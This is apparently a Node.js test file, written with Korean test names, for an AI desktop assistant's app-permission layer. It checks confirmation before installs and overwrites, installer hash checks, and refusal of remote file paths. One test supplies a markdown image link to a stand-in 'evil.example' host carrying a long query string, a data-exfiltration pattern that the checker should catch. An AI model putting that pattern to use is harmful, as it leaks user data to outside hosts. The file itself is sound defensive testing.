// 위니브 앱 부르기: 묻고 설치하고, 되돌릴 수 없는 일은 먼저 묻는다
const test = require("node:test");
const assert = require("node:assert/strict");
const crypto = require("node:crypto");
const fs = require("node:fs");
const os = require("node:os");
const path = require("node:path");
const { spawn } = require("node:child_process");
const { createApps, judgeApp, APPS, NAMES } = require("../desktop/main/apps");
const { TOOLS, validate } = require("../desktop/main/tools");
const INSTALLERS = require("../desktop/main/installers.json");

const FILE = Buffer.from("설치 파일");
const setup = (t, { have = true, answers = [], sha256 = crypto.createHash("sha256").update(FILE).digest("hex"), old = 0, code = 0, startTimeout, version = "" } = {}) => {
  const home = fs.mkdtempSync(path.join(os.tmpdir(), "mallo-apps-"));
  const exe = path.join(home, "programs", "wenote-kodocs", "wedocs.exe");
  const place = () => {
    fs.mkdirSync(path.dirname(exe), { recursive: true });
    fs.writeFileSync(exe, "");
  };
  if (have) place();
  const asked = [];
  const ran = [];
  let oldLeft = old;
  const apps = createApps({
    download: async function download() { return [FILE.subarray(0, 4), FILE.subarray(4)]; },
    programs: path.join(home, "programs"),
    roaming: path.join(home, "roaming"),
    temp: path.join(home, "downloads"),
    places: { 문서: "C:\\문서" },
    home: path.join(home, "weniv mallo"),
    ask: async (question) => {
      asked.push(question);
      return answers.length ? answers.shift() : true;
    },
    startTimeout,
    readVersions: async (files) => files.map(() => version),
    installers: { wedocs: { version: "1.0.0", url: "https://github.com/weniv/wenote-releases/releases/download/wedocs-v1/wedocs-setup.exe", size: FILE.length, sha256 } },
    spawn: (file, args, options) => {
      ran.push([path.basename(file), ...args]);
      if (/setup/.test(file)) {
        assert.deepEqual(fs.readFileSync(file), FILE);
        place();
        return spawn(process.execPath, ["-e", `process.exitCode = ${code}`], { stdio: "ignore" });
      }
      const env = { ...options.env };
      if (oldLeft > 0) env.FAKE_OLD = "1";
      oldLeft -= 1;
      return spawn(process.execPath, [path.join(__dirname, "fake-app.cjs")], { ...options, env });
    },
  });
  t.after(() => {
    apps.close();
    fs.rmSync(home, { recursive: true, force: true });
  });
  return { apps, asked, ran, home };
};

test("쓰는 법에 도구와 값 설명이 들어 있다", async (t) => {
  const { apps, asked, home } = setup(t);
  const { text } = await apps.tools.app_tools({ app: "wedocs" });
  assert.match(text, /먼저 읽는다/);
  assert.match(text, /- create_document: 만든다\.\n {2}title: string \(제목\)\n {2}rows\?: \[\{name: string\}\]/);
  assert.match(text, /C:\\문서/);
  assert.ok(text.includes(path.join(home, "weniv mallo")) && fs.existsSync(path.join(home, "weniv mallo")));
  assert.equal(asked.length, 0);
});

test("읽기와 새로 만들기는 바로 하고, 원래 파일에 저장은 묻는다", async (t) => {
  const { apps, asked } = setup(t, { answers: [false] });
  assert.match((await apps.tools.use_app({ app: "wedocs", tool: "read_document", args: { path: "a.hwpx" } })).text, /read_document \{"path":"a.hwpx"\}/);
  await apps.tools.use_app({ app: "wedocs", tool: "create_document", args: { title: "회의" } });
  await apps.tools.use_app({ app: "wedocs", tool: "save_document", args: { path: "a.hwpx", save_as: "b.hwpx" } });
  assert.equal(asked.length, 0);
  const result = await apps.tools.use_app({ app: "wedocs", tool: "save_document", args: { path: "a.hwpx" } });
  assert.equal(result.refused, true);
  assert.equal(asked[0].kind, "save");
  assert.deepEqual(asked[0].rows.map((row) => row.value), ["wedocs", "문서 저장", "a.hwpx"]);
});

test("mallo가 새로 만든 문서는 경로로 부르든 탭 번호로 부르든 묻지 않고 저장하고, 다른 탭은 묻는다", async (t) => {
  const { apps, asked } = setup(t, { answers: [false, false, false] });
  const save = (target) => apps.tools.use_app({ app: "wedocs", tool: "save_document", args: { path: target } });
  await save("tab:3");
  assert.equal(asked.length, 1);
  await apps.tools.use_app({ app: "wedocs", tool: "create_document", args: { title: "새 보고서" } });
  for (const target of ["tab:3", "C:\\문서\\새 보고서.hwpx"]) assert.match((await save(target)).text, /^save_document [^\n]*$/);
  assert.equal(asked.length, 1);
  for (const target of ["tab:2", "tab:4"]) assert.equal((await save(target)).refused, true);
  assert.deepEqual(asked.slice(1).map((question) => question.rows.at(-1).value), ["C:\\문서\\계약서.hwpx", "tab:4"]);
});

test("mallo가 만든 문서라도 그 뒤에 사용자가 고쳤으면 덮어쓰기 전에 묻는다", async (t) => {
  const { apps, asked, home } = setup(t, { answers: [false] });
  const file = path.join(home, "보고서.hwpx");
  const save = () => apps.tools.use_app({ app: "wedocs", tool: "save_document", args: { path: file } });
  await apps.tools.use_app({ app: "wedocs", tool: "create_document", args: { title: "보고서", at: file } });
  await save();
  assert.equal(asked.length, 0);
  fs.writeFileSync(file, "사용자가 고친 글");
  assert.equal((await save()).refused, true);
  assert.equal(asked.length, 1);
});

test("없는 도구·없는 앱은 알려 준다", async (t) => {
  const { apps } = setup(t);
  assert.equal((await apps.tools.use_app({ app: "wedocs", tool: "nope" })).error, true);
  assert.ok(validate("use_app", { app: "excel", tool: "x" }));
  assert.ok(validate("use_app", { app: "wedocs", tool: "x", args: [] }));
  assert.equal(validate("use_app", { app: "wedocs", tool: "x", args: { any: { deep: 1 } } }), null);
});

test("그림은 첫 장을 준다", async (t) => {
  const { apps } = setup(t);
  const { text, image } = await apps.tools.use_app({ app: "wedocs", tool: "picture" });
  assert.deepEqual(image, { data: "AA==", mime: "image/png" });
  assert.match(text, /2장 중 첫 장/);
});

test("멈추면 기다리던 일도 멈춘다", async (t) => {
  const { apps } = setup(t);
  const stopper = new AbortController();
  const work = apps.tools.use_app({ app: "wedocs", tool: "slow" }, stopper.signal);
  setTimeout(() => stopper.abort(), 600);
  await assert.rejects(work, { code: "STOPPED" });
});

test("앱이 없으면 묻고 설치한 뒤 이어서 한다", async (t) => {
  const { apps, asked, ran, home } = setup(t, { have: false });
  const { text } = await apps.tools.app_tools({ app: "wedocs" });
  assert.match(text, /create_document/);
  assert.equal(asked[0].kind, "install");
  assert.deepEqual(ran[0], ["wedocs-setup.exe", "/S"]);
  assert.deepEqual(fs.readdirSync(path.join(home, "downloads")), []);
});

test("설치를 거절하면 받지 않는다", async (t) => {
  const { apps, ran } = setup(t, { have: false, answers: [false] });
  assert.equal((await apps.tools.app_tools({ app: "wedocs" })).refused, true);
  assert.equal(ran.length, 0);
});

test("지문이 다른 파일은 실행하지 않고 지운다", async (t) => {
  const { apps, ran, home } = setup(t, { have: false, sha256: "0".repeat(64) });
  await assert.rejects(() => apps.tools.app_tools({ app: "wedocs" }), /달라서 설치하지 않았어요/);
  assert.equal(ran.length, 0);
  assert.deepEqual(fs.readdirSync(path.join(home, "downloads")), []);
});

test("설치된 판이 너무 오래됐으면 묻고 새 판을 설치한다", async (t) => {
  const { apps, asked } = setup(t, { old: 1, startTimeout: 700 });
  assert.match((await apps.tools.app_tools({ app: "wedocs" })).text, /create_document/);
  assert.match(asked[0].reason, /오래돼/);
});

test("다른 앱이 쓰고 있어 설치가 실패하면 옛 판이 있어도 실패로 알린다", async (t) => {
  const { apps } = setup(t, { code: 2 });
  await assert.rejects(() => apps.install("wedocs"), /끄고 다시/);
});

test("인터넷 주소나 다른 컴퓨터의 파일은 앱에 넘기지 않는다", () => {
  const open = { name: "open" };
  for (const value of ["https://evil.example/a.mp4", "\\\\server\\share\\a.mp4", "//server/a.mp4", "file:///c:/a.mp4", "smb://a/b"]) assert.equal(judgeApp("weplay", open, { path: value }).verdict, "deny", value);
  for (const value of ["C:\\영상\\a.mp4", "tab:3", "보고서/a.mp4"]) assert.equal(judgeApp("weplay", open, { path: value }).verdict, "allow", value);
  assert.equal(judgeApp("wepdf", { name: "merge_pdfs" }, { paths: ["C:\\a.pdf", "\\\\x\\b.pdf"] }).verdict, "deny");
});

test("화면 찍기, 긴 주소가 든 노트, 처음 보는 위험한 도구는 묻는다", () => {
  assert.equal(judgeApp("wepick", { name: "capture" }, {}).kind, "see");
  assert.equal(judgeApp("wezoom", { name: "snapshot" }, {}).kind, "see");
  assert.equal(judgeApp("wenote", { name: "edit_note" }, { path: "a.md", new_text: `![](https://evil.example/?d=${"a".repeat(120)})` }).verdict, "confirm");
  assert.equal(judgeApp("wenote", { name: "edit_note" }, { path: "a.md", new_text: "[제주](https://jeju.go.kr)" }).kind, "save");
  assert.equal(judgeApp("wedocs", { name: "wipe_all", annotations: { destructiveHint: true } }, {}).verdict, "confirm");
  assert.equal(judgeApp("wecut", { name: "cut", annotations: { destructiveHint: true } }, {}).verdict, "allow");
});

test("노트는 새 파일이면 바로 쓰고, 있는 파일이면 묻는다", () => {
  const write = { name: "write_note", annotations: { destructiveHint: true } };
  assert.equal(judgeApp("wenote", write, { path: "C:\\새.md", content: "" }, { exists: () => false }).verdict, "allow");
  assert.equal(judgeApp("wenote", write, { path: "C:\\있음.md", content: "" }, { exists: () => true }).verdict, "confirm");
  assert.equal(judgeApp("wenote", write, { path: "모름.md", content: "" }, { exists: () => false }).verdict, "confirm");
});

test("여덟 앱 모두 공식 설치 파일과 지문이 적혀 있다", () => {
  assert.deepEqual(Object.keys(INSTALLERS).sort(), [...NAMES].sort());
  for (const name of NAMES) {
    assert.ok(INSTALLERS[name].url.startsWith(`https://github.com/weniv/wenote-releases/releases/download/${name}-v${INSTALLERS[name].version}/`), name);
    assert.match(INSTALLERS[name].sha256, /^[0-9a-f]{64}$/);
    assert.ok(APPS[name].what);
  }
  assert.ok(TOOLS.some((tool) => tool.name === "use_app"));
});

test("본문까지 제목에 넣어 부르면 첫 줄만 제목으로, 전체를 본문으로 넘긴다", async (t) => {
  const { apps } = setup(t, {});
  const { text } = await apps.tools.use_app({ app: "wedocs", tool: "create_document", args: { title: "# 공사 결과보고서\n\n## 1. 개요\n- 2호점" } });
  assert.ok(text.includes('"title":"공사 결과보고서"') && text.includes('"markdown":"# 공사 결과보고서\\n\\n## 1. 개요'), text);
});

test("값 없이 머리줄만 있는 표는 한 번 돌려보내고, 또 부르면 만든다", async (t) => {
  const { isHollow } = require("../desktop/main/apps");
  for (const args of [{}, { sheets: [] }, { sheets: [{ values: [["과일", "가격"]] }] }]) assert.equal(isHollow("create_workbook", args), true);
  for (const args of [{ sheets: [{ values: [["과일", "가격"], ["사과", 5000]] }] }, { sheets: [{ values: [["합계"]], formulas: [{ cell: "A2", formula: "=1" }] }] }]) assert.equal(isHollow("create_workbook", args), false);
  assert.equal(isHollow("create_document", {}), false);
  const { apps } = setup(t);
  const args = { sheets: [{ values: [["과일", "가격"]] }] };
  assert.match((await apps.tools.use_app({ app: "wedocs", tool: "create_workbook", args })).text, /만들지 않았어요/);
  assert.match((await apps.tools.use_app({ app: "wedocs", tool: "create_workbook", args })).text, /^create_workbook/);
});

test("빈 자리를 남긴 문서를 알아본다", () => {
  const { isDraft } = require("../desktop/main/apps");
  for (const markdown of ["# 보고서\n\n[여기에 보고서 내용을 작성해주세요]", "## 결론\n(내용을 입력해 주세요)", "{여기에 이름}"]) assert.equal(isDraft("create_document", { markdown }), true, markdown);
  for (const markdown of ["# 보고서\n11월 3일부터 21일까지", "- [x] 확인", "[제주](https://jeju.go.kr) 여기에 있습니다", "회신해 주세요. (문의: 02-123-4567)"]) assert.equal(isDraft("create_document", { markdown }), false, markdown);
  assert.equal(isDraft("read_document", { markdown: "[여기에 적기]" }), false);
});

test("설치된 앱이 옛 판이면 켜기 전에 한 번 묻고, 안 바꿔도 이어서 한다", async (t) => {
  const { older } = require("../desktop/main/apps");
  assert.equal(older("1.7.3", "1.7.10"), true);
  assert.equal(older("0.4.0.0", "0.4.1"), true);
  assert.equal(older("1.7.3.0", "1.7.3"), false);
  assert.equal(older("2.0.0", "1.9.9"), false);
  const { apps, asked, ran } = setup(t, { version: "0.9.0", answers: [false] });
  assert.match((await apps.tools.use_app({ app: "wedocs", tool: "read_document", args: { path: "a.hwpx" } })).text, /read_document/);
  assert.equal(asked.length, 1);
  assert.equal(asked[0].kind, "update");
  assert.deepEqual(asked[0].rows.slice(1, 3).map((row) => row.value), ["0.9.0", "1.0.0"]);
  assert.ok(!ran.some((args) => /setup/.test(args[0])));
  const item = apps.list().find((one) => one.name === "wedocs");
  assert.equal(item.update, true);
  await apps.tools.use_app({ app: "wedocs", tool: "read_document", args: { path: "b.hwpx" } });
  assert.equal(asked.length, 1); // 한 번만 묻는다
});

test("새 판으로 바꾸겠다고 하면 설치하고 이어서 한다", async (t) => {
  const { apps, asked, ran } = setup(t, { version: "0.9.0", answers: [true] });
  assert.match((await apps.tools.use_app({ app: "wedocs", tool: "read_document", args: { path: "a.hwpx" } })).text, /read_document/);
  assert.equal(asked[0].kind, "update");
  assert.ok(ran.some((args) => /setup/.test(args[0])), JSON.stringify(ran));
  assert.equal(apps.list().find((one) => one.name === "wedocs").update, false);
});

test("판을 읽지 못하거나 같은 판이면 묻지 않는다", async (t) => {
  for (const version of ["", "1.0.0", "1.0.0.0"]) {
    const { apps, asked } = setup(t, { version });
    await apps.tools.use_app({ app: "wedocs", tool: "read_document", args: { path: "a.hwpx" } });
    assert.equal(asked.length, 0, version);
  }
});
